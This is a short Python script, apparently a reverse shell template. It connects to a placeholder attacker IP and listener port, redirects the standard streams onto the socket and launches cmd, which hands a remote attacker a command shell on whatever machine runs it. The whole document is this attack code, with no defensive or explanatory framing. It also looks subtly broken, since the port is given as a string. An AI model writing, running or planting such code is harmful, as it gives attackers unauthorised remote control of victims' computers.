
import socket, subprocess, os

HOST = "[address ip for atacker]"
PORT = "[listener ex:(4444)]"           

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["cmd"])
